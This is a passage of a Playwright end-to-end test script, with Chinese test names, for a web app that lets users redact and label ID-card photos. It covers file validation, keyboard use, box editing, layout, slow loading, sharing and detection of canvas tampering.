      await p.locator("#iw-date").fill("");
      await next(p);
      await p.getByText("選一下日期").waitFor();
      const wide = await p.evaluate(() => document.documentElement.scrollWidth - innerWidth);
      assert.ok(wide <= 0, `頁面變寬 ${wide}`);
      await ctx.close();
    }],
    ["表情符號、30 個字、英文名字都印得出來", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      for (const [i, [to, use]] of [["🐱👨‍👩‍👧房東", "租屋🏠"], ["長".repeat(30), "字".repeat(30)], ["Alexander Hamilton Co., Ltd", "Employment onboarding"]].entries()) {
        await fill(p, to, use);
        await next(p);
        await finish(p);
        const s = await save(p, `text-${i}`);
        cleanFile(s.bytes);
        await btn(p, /寫用途/).click();
      }
      await ctx.close();
    }],
    ["選錯檔案：PDF、空檔、壞圖、HEIC、文字檔，都有說怎麼辦，原本的照片還在", async () => {
      const { ctx, page: p } = await open();
      const say = async (f, re) => {
        await choose(p, f);
        await p.getByRole("alert").filter({ hasText: re }).waitFor({ timeout: 5000 });
      };
      await say(file(Buffer.from("%PDF-1.7"), "a.pdf", "application/pdf"), /不收 PDF/);
      await say(file(Buffer.alloc(0), "a.jpg"), /空的/);
      await say(file(jpg.subarray(0, 300), "a.jpg"), /打不開/);
      await say(file(Buffer.from("....ftypheic"), "IMG_1.HEIC", "image/heic"), /HEIC/);
      await say(file(Buffer.from("hi"), "a.txt", "text/plain"), /不是照片/);
      await start(p).waitFor();
      await choose(p, file(jpg));
      await p.locator("#iw-to").waitFor();
      await say(file(Buffer.from("hi"), "a.txt", "text/plain"), /不是照片/);
      assert.equal(await COUNT(p), 1);
      await ctx.close();
    }],
    ["只用鍵盤：選工具、加框、移動、改大小、刪掉、復原、存檔", async () => {
      const { ctx, page: p } = await open({ viewport: { width: 1280, height: 800 } });
      await choose(p, file(jpg));
      await p.locator("#iw-to").focus();
      await p.keyboard.type("Landlord");
      await p.keyboard.press("Tab");
      await p.keyboard.type("Rent");
      await p.keyboard.press("Enter");
      await btn(p, /看成品/).waitFor();
      await p.getByRole("radio", { name: "拉框" }).focus();
      await p.keyboard.press("Enter");
      await btn(p, "直接加一個框").focus();
      await p.keyboard.press("Enter");
      await btn(p, "刪掉這個").waitFor();
      assert.ok(await board(p).evaluate((e) => e === document.activeElement));
      const before = await look(p);
      for (let i = 0; i < 20; i++) await p.keyboard.press("ArrowRight");
      for (let i = 0; i < 10; i++) await p.keyboard.press("Shift+ArrowDown");
      const after = await look(p);
      const black = ({ img }) => { let n = 0, sx = 0; for (let i = 0; i < img.data.length; i += 3) if (img.data[i] + img.data[i + 1] + img.data[i + 2] < 9) { n++; sx += (i / 3) % img.w; } return { n, x: sx / n }; };
      const A = black(before), B = black(after);
      assert.ok(B.x > A.x + 20 && B.n > A.n * 1.2, `${JSON.stringify(A)} ${JSON.stringify(B)}`);
      await p.keyboard.press("Delete");
      assert.equal(black(await look(p)).n < A.n * 0.05, true);
      await p.keyboard.press("Control+z");
      assert.ok(black(await look(p)).n > A.n);
      await p.keyboard.press("+");
      await btn(p, "做好了，看成品").focus();
      await p.keyboard.press("Enter");
      await p.locator(".iw-final img").waitFor();
      await ctx.close();
    }],
    ["框可以再調：拖圓點改大小、按住移動、點空白取消選取", async () => {
      const { ctx, page: p } = await open({ viewport: { width: 1280, height: 800 } });
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await p.getByRole("radio", { name: "拉框" }).click();
      const { box: b } = await look(p);
      const area = async () => { const { img } = await look(p); let l = 1e9, r = -1, t = 1e9, bt = -1; for (let i = 0; i < img.data.length; i += 3) if (img.data[i] + img.data[i + 1] + img.data[i + 2] < 6) { const x = (i / 3) % img.w, y = Math.floor(i / 3 / img.w); l = Math.min(l, x); r = Math.max(r, x); t = Math.min(t, y); bt = Math.max(bt, y); } return [l / 2, t / 2, r / 2, bt / 2].map(Math.round); };
      await dragBox(p, b.x + 200, b.y + 150, b.x + 350, b.y + 220);
      const one = await area();
      assert.equal(await btn(p, "刪掉這個").count(), 0, "剛畫完不該自動選取");
      await p.mouse.click(b.x + 275, b.y + 185);
      await dragBox(p, b.x + 350 + 9, b.y + 220 + 9, b.x + 450 + 9, b.y + 270 + 9);
      const two = await area();
      assert.ok(Math.abs(two[2] - one[2] - 100) <= 3 && Math.abs(two[3] - one[3] - 50) <= 3 && Math.abs(two[0] - one[0]) <= 2, `${one} → ${two}`);
      await dragBox(p, b.x + 300, b.y + 200, b.x + 330, b.y + 240);
      const three = await area();
      assert.ok(Math.abs(three[0] - two[0] - 30) <= 3 && Math.abs(three[1] - two[1] - 40) <= 3, `${two} → ${three}`);
      await p.mouse.click(b.x + 60, b.y + 60);
      assert.equal(await btn(p, "刪掉這個").count(), 0);
      await p.mouse.click(b.x + 330, b.y + 240);
      await btn(p, "刪掉這個").click();
      await btn(p, "沒有要遮的，看成品").waitFor();
      await ctx.close();
    }],
    ["轉橫再轉回來：黑框位置不變，頁面沒有左右捲動", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      const b = await board(p).boundingBox();
      await dragBox(p, b.x + 100, b.y + 160, b.x + 260, b.y + 162);
      const a = await look(p);
      for (const viewport of [{ width: 740, height: 330 }, { width: 390, height: 760 }]) {
        await p.setViewportSize(viewport);
        await p.waitForTimeout(250);
        const wide = await p.evaluate(() => document.documentElement.scrollWidth - innerWidth);
        assert.ok(wide <= 0, `${viewport.width} 寬時多出 ${wide}`);
      }
      await board(p).scrollIntoViewIfNeeded();
      const c = await look(p);
      let d = 0;
      assert.deepEqual([a.img.w, a.img.h], [c.img.w, c.img.h]);
      for (let i = 0; i < a.img.data.length; i++) d += Math.abs(a.img.data[i] - c.img.data[i]);
      assert.ok(d / a.img.data.length < 2, `前後差 ${(d / a.img.data.length).toFixed(2)}`);
      await ctx.close();
    }],
    ["網路很慢：程式還沒到就先選照片，載好後會接著打開", async () => {
      const { ctx, page: p } = await open({}, {
        wait: "commit",
        before: (page) => page.route(/_next\/static\/.*\.js/, async (r) => { await new Promise((ok) => setTimeout(ok, 2500)); await r.continue(); }),
      });
      await p.getByText("載入中").waitFor();
      await choose(p, file(jpg));
      await p.locator("#iw-to").waitFor({ timeout: 15000 });
      await ctx.close();
    }],
    ["玩過假證件再換自己的照片：自動填的「王房東」不會印到真的證件上", async () => {
      const { ctx, page: p } = await open();
      await btn(p, "先拿假證件試試").click();
      assert.equal(await p.locator("#iw-to").inputValue(), "王房東");
      await next(p);
      await finish(p);
      await choose(p, file(jpg));
      await p.getByRole("heading", { name: "這張要給誰、做什麼用？" }).waitFor();
      await next(p);
      await p.getByText("「交給誰」還沒填").waitFor();
      assert.equal(await p.locator("#iw-to").inputValue(), "");
      await ctx.close();
    }],
    ["做完清掉：照片和字都不見，可以重來", async () => {
      const { ctx, page: p } = await open();
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await finish(p);
      await btn(p, "做完了，照片和字都清掉").click();
      await start(p).waitFor();
      assert.equal(await btn(p, "繼續弄剛才那張").count(), 0);
      await p.goForward().catch(() => {});
      await p.waitForTimeout(300);
      await start(p).waitFor();
      await ctx.close();
    }],
    ["LINE 內建瀏覽器大小：第一眼看得到標題、示範和按鈕，也提醒換瀏覽器", async () => {
      const { ctx, page: p } = await open({ viewport: { width: 360, height: 560 }, userAgent: engine === "firefox" ? undefined : LINE_UA });
      if (engine !== "firefox") assert.match(await p.getByRole("link", { name: /先換到瀏覽器/ }).getAttribute("href"), /openExternalBrowser=1/);
      const y = await p.locator("label[for=iw-file]").boundingBox();
      await p.screenshot({ path: path.join(OUT, `${engine}-line.png`) });
      assert.ok(y.y + y.height <= 560, `按鈕底在 ${y.y + y.height}`);
      const wide = await p.evaluate(() => document.documentElement.scrollWidth - innerWidth);
      assert.ok(wide <= 0, `頁面寬了 ${wide}`);
      await ctx.close();
    }],
    ["iPhone 走分享選單，交出去的是同一個檔案", async () => {
      const { ctx, page: p } = await open(
        { userAgent: "Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1" },
        { before: (page) => page.addInitScript(() => {
          navigator.canShare = () => true;
          navigator.share = async (d) => { const f = d.files[0]; window.__shared = { name: f.name, type: f.type, size: f.size, keys: Object.keys(d) }; };
        }) },
      );
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await finish(p);
      await p.getByRole("link", { name: "存圖片或傳出去" }).click();
      const s = await p.waitForFunction(() => window.__shared).then((h) => h.jsonValue());
      assert.equal(s.type, "image/jpeg");
      assert.match(s.name, /^證件影本-\d{8}\.jpg$/);
      assert.deepEqual(s.keys, ["files"]);
      assert.ok(s.size > 10000);
      await ctx.close();
    }],
    ["瀏覽器偷換圖片（防追蹤設定）：自己檢查得出來，不給壞掉的圖", async () => {
      const { ctx, page: p } = await open({}, { before: (page) => page.addInitScript(() => {
        const real = HTMLCanvasElement.prototype.toBlob;
        HTMLCanvasElement.prototype.toBlob = function (cb, ...a) {
          const g = this.getContext("2d");
          for (let i = 0; i < 4000; i++) { g.fillStyle = `hsl(${Math.random() * 360} 90% 50%)`; g.fillRect(Math.random() * this.width, Math.random() * this.height, 60, 60); }
          return real.call(this, cb, ...a);
        };
      }) });
      await choose(p, file(jpg));
      await fill(p);
      await next(p);
      await btn(p, /看成品/).click();
      await p.getByText("發現圖跟畫面上不一樣").waitFor({ timeout: 15000 });
      assert.equal(await p.locator(".iw-final").count(), 0);
      await ctx.close();
    }],
  ];
  // 四個一起跑，互相不影響
  const queue = [...jobs];
  await Promise.all(Array.from({ length: 4 }, async () => {
    while (queue.length) await step(...queue.shift());
  }));
}

try {
  await { privacy, pixels, messy }[group]();
  await step("過程中主控台沒有錯誤", async () => assert.deepEqual([...new Set(errors)], []));
} finally {
  await browser.close();
  const record = { group, engine, when: new Date().toISOString(), target: URL_, passed: log.length - failed, failed, steps: log };
  fs.writeFileSync(path.join(OUT, `${engine}-${group}.json`), JSON.stringify(record, null, 1));
  console.log(`${engine} ${group}：過 ${record.passed}，沒過 ${failed}　紀錄在 ${OUT}`);
}
process.exitCode = failed ? 1 : 0;
